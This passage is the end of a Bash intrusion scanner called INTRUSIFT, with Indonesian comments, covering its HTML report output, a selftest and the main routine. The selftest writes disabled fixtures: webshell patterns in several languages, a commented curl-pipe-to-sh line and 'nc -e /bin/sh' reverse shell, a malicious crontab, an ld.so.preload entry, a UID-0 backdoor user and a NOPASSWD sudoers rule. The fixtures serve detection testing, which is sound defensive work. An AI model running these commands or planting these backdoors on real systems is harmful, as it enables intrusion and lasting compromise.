    printf '.sev{padding:.15rem .5rem;border-radius:.3rem;font-weight:700;font-size:.75rem}\n'
    printf '.s-CRITICAL{background:#7f1d1d}.s-HIGH{background:#7c2d12}.s-MEDIUM{background:#78350f}.s-LOW{background:#334155}.s-INFO{background:#1e3a8a}\n'
    printf '.meta{color:#94a3b8;font-size:.85rem}\n@media(max-width:640px){td,th{padding:.35rem .3rem}}\n'
    printf '</style>\n</head>\n<body>\n<main>\n'
    printf '<h1>Laporan INTRUSIFT v%s</h1>\n' "$VERSION"
    printf '<p class="meta">Host %s &middot; %s &middot; webroot: %s &middot; sysroot: %s &middot; file kandidat: %s</p>\n' \
      "$(html_esc "$host")" "$(html_esc "$now")" "$(html_esc "${WEBROOTS[*]}")" "$(html_esc "$SYSROOT")" "${FILES_TOTAL:-0}"
    printf '<div class="cards">\n'
    for sev in "${SEV_ORDER[@]}"; do
      n=$(sev_count "$sev")
      case "$sev" in CRITICAL) cls=crit;; HIGH) cls=high;; MEDIUM) cls=med;; LOW) cls=low;; *) cls=info;; esac
      printf '<div class="card %s"><span>%s</span><b>%d</b></div>\n' "$cls" "$sev" "$n"
    done
    printf '</div>\n<div class="tblwrap"><table>\n<tr><th>Severity</th><th>File</th><th>Baris</th><th>Aturan</th><th>Cuplikan / Arti</th></tr>\n'
    for sev in "${SEV_ORDER[@]}"; do
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        printf '<tr><td><span class="sev s-%s">%s</span></td><td class="code">%s:%s</td><td>%s</td><td class="code">%s</td><td>%s%s</td></tr>\n' \
          "$sev" "$sev" "$(html_esc "${F_FILE[$i]}")" "${F_LINE[$i]}" \
          "$(html_esc "${F_CAT[$i]}")" "$(html_esc "${F_RULE[$i]}")" \
          "$(html_esc "${F_SNIP[$i]}")" "$([[ -n "${F_NOTE[$i]}" ]] && printf '<br><small>%s</small>' "$(html_esc "${F_NOTE[$i]}")")"
      done
    done
    (( TOTAL_FINDINGS == 0 )) && printf '<tr><td colspan="5">Tidak ada temuan.</td></tr>\n'
    printf '</table></div>\n</main>\n</body>\n</html>\n'
  } > "$OUT_HTML"
  return 0
}

# ----------------------------------------------------------------------------
# Selftest: fixture inert (if(false)) + sysroot palsu, verifikasi deteksi
# ----------------------------------------------------------------------------
selftest() {
  local t
  t=$(mktemp -d /tmp/intrusift-selftest.XXXXXX) || { errm "mktemp gagal"; return 2; }
  trap 'rm -rf "$t"' EXIT
  mkdir -p "$t/web/uploads" "$t/sys/etc/cron.d" "$t/sys/etc/systemd/system" \
           "$t/sys/root/.ssh" "$t/sys/dev/shm" "$t/sys/tmp" "$t/sys/etc/sudoers.d" \
           "$t/sys/home/u/.ssh" "$t/out/.work"

  cat > "$t/web/clean_index.php" <<'EOF'
<?php
// halaman normal (fixture bersih)
$page = $_GET['page'] ?? 'home';
echo htmlspecialchars($page);
$data = base64_decode($b64chunk);
mail('admin@example.invalid', 'form', $msg);
EOF
  cat > "$t/web/shell_eval.php" <<'EOF'
<?php
/* FIXTURE UJI — NON-FUNGSIONAL (if(false)) */
if (false) {
    eval($_POST['cmd']);
}
EOF
  local b64
  b64=$(printf 'A%.0s' $(seq 1 320))
  { printf '<?php\n/* FIXTURE UJI — NON-FUNGSIONAL */\nif (false) { $p = "%s"; echo eval(gzinflate(base64_decode($p))); }\n' "$b64"; } > "$t/web/shell_chain.php"
  cat > "$t/web/shell_wso.php" <<'EOF'
<?php
/* WSO 2.5.1 FIXTURE UJI — NON-FUNGSIONAL */
if (false) { system($_GET['c']); }
EOF
  cat > "$t/web/uploads/avatar.php" <<'EOF'
<?php
/* FIXTURE UJI uploader — NON-FUNGSIONAL */
if (false) { move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']); }
EOF
  cat > "$t/web/.cache.php" <<'EOF'
<?php
/* FIXTURE UJI dotfile — NON-FUNGSIONAL */
if (false) { echo shell_exec($_GET['x']); }
EOF
  cat > "$t/web/image.php.jpg" <<'EOF'
GIF89a
<?php /* FIXTURE UJI — NON-FUNGSIONAL */ if (false) { system($_GET['c']); }
EOF
  cat > "$t/web/page.jsp" <<'EOF'
<%-- FIXTURE UJI --%>
<% if (false) { Runtime.getRuntime().exec(request.getParameter("cmd")); } %>
EOF
  cat > "$t/web/page.aspx" <<'EOF'
<%@ Page Language="C#" %>
<% if (false) { /* FIXTURE UJI */ eval(Request["z0"]); } %>
EOF
  cat > "$t/web/shell_hex.php" <<'EOF'
<?php
/* FIXTURE UJI hex-eval — NON-FUNGSIONAL */
if (false) { $x = "\x65\x76\x61\x6c\x28\x24\x5f"; }
EOF
  cat > "$t/web/shell_backtick.php" <<'EOF'
<?php
/* FIXTURE UJI backtick — NON-FUNGSIONAL */
if (false) { $o = `$_GET['c']`; }
EOF
  cat > "$t/web/shell_multi.php" <<'EOF'
<?php
/* FIXTURE UJI multiline — NON-FUNGSIONAL */
if (false) {
    eval(
        $_POST['payload']
    );
}
EOF
  cat > "$t/web/shell_flat.php" <<'EOF'
<?php
/* FIXTURE UJI flatline — NON-FUNGSIONAL */
if (false) {
    $x = base64_decode($p);
    system($x);
}
EOF
  cat > "$t/web/corr_test.php" <<'EOF'
<?php
/* FIXTURE UJI korelasi — NON-FUNGSIONAL */
if (false) {
    $d = str_rot13($s);
    $t = $_GET['k'];
    run($d);
}
function run($c){ system($c); }
EOF
  cat > "$t/web/shell_node.js" <<'EOF'
// FIXTURE UJI Node — NON-FUNGSIONAL
if (false) { require('child_process').exec(req.query.cmd); }
EOF
  cat > "$t/web/page2.jsp" <<'EOF'
<%-- FIXTURE UJI spasi — NON-FUNGSIONAL --%>
<% if (false) { Runtime . getRuntime () . exec ( request.getParameter("cmd") ); } %>
EOF
  cat > "$t/web/page2.aspx" <<'EOF'
<%@ Page Language="C#" %>
<% if (false) { System.Diagnostics.Process.Start(Request["cmd"]); } %>
EOF
  cat > "$t/web/dropper.sh" <<'EOF'
#!/bin/sh
exit 0
# FIXTURE UJI — NON-FUNGSIONAL (komentar)
# curl -fsSL http://example.invalid/i | sh
# nc -e /bin/sh 10.0.0.1 4444
EOF
  cat > "$t/web/shell.cgi.py" <<'EOF'
import os, sys
if False:
    os.system(sys.argv[1])
EOF
  cat > "$t/web/dl.pl" <<'EOF'
#!/usr/bin/perl
if (0) { system(param('cmd')); }
EOF
  printf 'DB_PASSWORD=rahasia\n' > "$t/web/.env"
  printf 'php_value auto_prepend_file /tmp/x.php\n' > "$t/web/.htaccess"

  printf '17 * * * * root curl -fsSL http://example.invalid/e.sh | sh\n' > "$t/sys/etc/crontab"
  printf '0 2 * * * root /usr/local/bin/backup.sh\n' > "$t/sys/etc/cron.d/backup"
  printf 'command="/dev/shm/.u" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest fixture\n' > "$t/sys/root/.ssh/authorized_keys"
  printf '[Service]\nExecStart=/dev/shm/.x\n' > "$t/sys/etc/systemd/system/sysupdate.service"
  printf '/dev/shm/libx.so\n' > "$t/sys/etc/ld.so.preload"
  printf 'root:x:0:0:root:/root:/bin/bash\nhacker:x:0:0:bd:/root:/bin/bash\n' > "$t/sys/etc/passwd"
  printf 'nobody ALL=(ALL) NOPASSWD:ALL\n' > "$t/sys/etc/sudoers.d/zz"
  printf '#!/bin/sh\nexit 0\n' > "$t/sys/dev/shm/.x"
  chmod 755 "$t/sys/dev/shm/.x"

  # konfigurasi scan mengarah ke fixture
  WEBROOTS=("$t/web"); SYSROOT="$t/sys"; OUTDIR="$t/out"
  WORKDIR="$t/out/.work"; ERRLOG="$WORKDIR/errors.log"
  FILES_LIST="$WORKDIR/files.list"; SUSALL="$WORKDIR/suspects.list"; ALLLIST="$WORKDIR/allfiles.list"
  OUT_TXT="$OUTDIR/report.txt"; OUT_JSON="$OUTDIR/report.json"
  OUT_CSV="$OUTDIR/report.csv"; OUT_HTML="$OUTDIR/report.html"
  NO_COLOR=1 QUIET=1 FILES_TOTAL=0 DOTCOUNT=0 RECENTCOUNT=0
  load_rules
  log "selftest: menjalankan mesin deteksi atas fixture..."
  scan_root "$t/web" 0
  run_persistence
  write_txt; write_json; write_csv; write_html

  if ! command -v python3 >/dev/null 2>&1; then
    warn "python3 tidak ada — verifikasi JSON dilewati (laporan tetap dibuat)"
    ls -l "$OUTDIR" && return 0
  fi
  export ST_OUT="$OUTDIR"
  python3 - <<'PYEOF'
import json, os, sys
out = os.environ['ST_OUT']
d = json.load(open(os.path.join(out, 'report.json')))
rules = {f['rule'] for f in d['findings']}
required = ['EVAL_INPUT','PARAM_SHELLNAME','EVAL_GENERIC','CMD_INPUT','SYSTEM_STANDALONE',
            'WEBSHELL_NAMES','EVAL_DECODE_CHAIN','DECODE_CHAIN','B64_BLOB','DOUBLE_EXT',
            'HIDDEN_SCRIPT','UPLOAD_DIR_SCRIPT','UPLOAD_INPUT','PHP_IN_IMAGE','JSP_RUNTIME',
            'JSP_EXEC_PARAM','ASP_EVAL','PY_EXEC_INPUT','PL_SYS_INPUT','ENV_FILE',
            'HTACCESS_TAMPER','CRON_SUSPICIOUS','SSH_FORCED_CMD','SYSTEMD_SUSPICIOUS',
            'LD_PRELOAD','PASSWD_UID0','TMP_EXEC','SUDOERS_NOPASSWD',
            'BACKTICK_INPUT','BACKTICK_VAR','HEX_EVAL','MULTILINE_EXEC_INPUT',
            'MULTILINE_DECODE_EXEC','JS_EXEC_INPUT','JS_CHILDPROC','SHELL_DOWNPIPE',
            'SHELL_REVCONN','ASPX_PROC_REQ','CORR_FULL']
missing = [r for r in required if r not in rules]
clean_bad = [f for f in d['findings'] if 'clean_index' in f['file'] and f['severity'] in ('CRITICAL','HIGH','MEDIUM')]
csv_lines = sum(1 for _ in open(os.path.join(out,'report.csv'))) - 1
html = open(os.path.join(out,'report.html')).read()
txt = open(os.path.join(out,'report.txt')).read()
fails = []
if missing: fails.append('aturan tidak terdeteksi: %s' % missing)
if clean_bad: fails.append('file bersih terdeteksi: %s' % [f['rule'] for f in clean_bad])
if csv_lines != d['summary']['total']: fails.append('CSV baris %d != total temuan %d' % (csv_lines, d['summary']['total']))
if '<table' not in html or 'viewport' not in html: fails.append('HTML tidak lengkap')
if 'RINGKASAN' not in txt: fails.append('TXT tidak lengkap')
print('  JSON valid          : OK')
print('  total temuan        : %d (CRITICAL=%d HIGH=%d)' % (d['summary']['total'], d['summary']['CRITICAL'], d['summary']['HIGH']))
print('  file bersih         : %s' % ('BERSIH' if not clean_bad else 'DILAPOR SALAH'))
if fails:
    print('SELFTEST GAGAL:'); [print('  -', x) for x in fails]; sys.exit(1)
print('SELFTEST LULUS')
PYEOF
  local rc=$?
  if (( rc == 0 )); then okm "Selftest lulus — mesin deteksi & keempat penulis output bekerja"; else errm "Selftest GAGAL"; fi
  return $rc
}

# ----------------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------------
main() {
  parse_args "$@"
  load_rules
  if (( SELFTEST )); then selftest; exit $?; fi

  mkdir -p "$OUTDIR/.work" || { errm "Tidak bisa membuat $OUTDIR"; exit 2; }
  WORKDIR="$OUTDIR/.work"
  ERRLOG="$WORKDIR/errors.log"; FILES_LIST="$WORKDIR/files.list"; SUSALL="$WORKDIR/suspects.list"; ALLLIST="$WORKDIR/allfiles.list"
  OUT_TXT="$OUTDIR/report.txt"; OUT_JSON="$OUTDIR/report.json"
  OUT_CSV="$OUTDIR/report.csv"; OUT_HTML="$OUTDIR/report.html"
  FILES_TOTAL=0

  log "${C_B}INTRUSIFT v${VERSION} — Linux Threat Detection & Digital Forensics Scanner${C_0}"
  log "${C_DIM}webroot: ${WEBROOTS[*]} | sysroot: $SYSROOT${C_0}"

  local idx=0 root
  for root in "${WEBROOTS[@]}"; do
    scan_root "$root" "$idx"
    idx=$((idx + 1))
  done

  if (( DO_PERSIST )); then
    run_persistence
  else
    log "${C_DIM}persistence check dilewati (--no-persistence/--fast)${C_0}"
  fi

  # catatan permission denied
  if [[ -s "$ERRLOG" ]]; then
    local nd
    nd=$(grep -ci 'permission denied' "$ERRLOG" 2>/dev/null || true)
    (( nd > 0 )) && add_finding INFO sistem "stderr" 0 PERM_DENIED "$nd lokasi ditolak akses" \
      "Beberapa berkas/direktori tidak terbaca — jalankan ulang sebagai root untuk hasil lengkap."
  fi

  write_txt; write_json; write_csv; write_html

  log ""
  hdr "Ringkasan"
  log "  ${C_RED}CRITICAL : $N_CRIT${C_0}"
  log "  HIGH     : $N_HIGH"
  log "  ${C_YEL}MEDIUM   : $N_MED${C_0}"
  log "  LOW      : $N_LOW"
  log "  INFO     : $N_INFO"
  log "  ${C_B}total    : $TOTAL_FINDINGS${C_0} (file kandidat: $FILES_TOTAL)"
  (( CAPPED )) && warn "batas temuan tercapai ($MAX_FINDINGS) — hasil dipangkas"
  log ""
  okm "Laporan tersimpan di: $OUTDIR"
  log "  report.txt  report.json  report.csv  report.html"

  (( N_CRIT + N_HIGH > 0 )) && exit 1
  exit 0
}

main "$@"
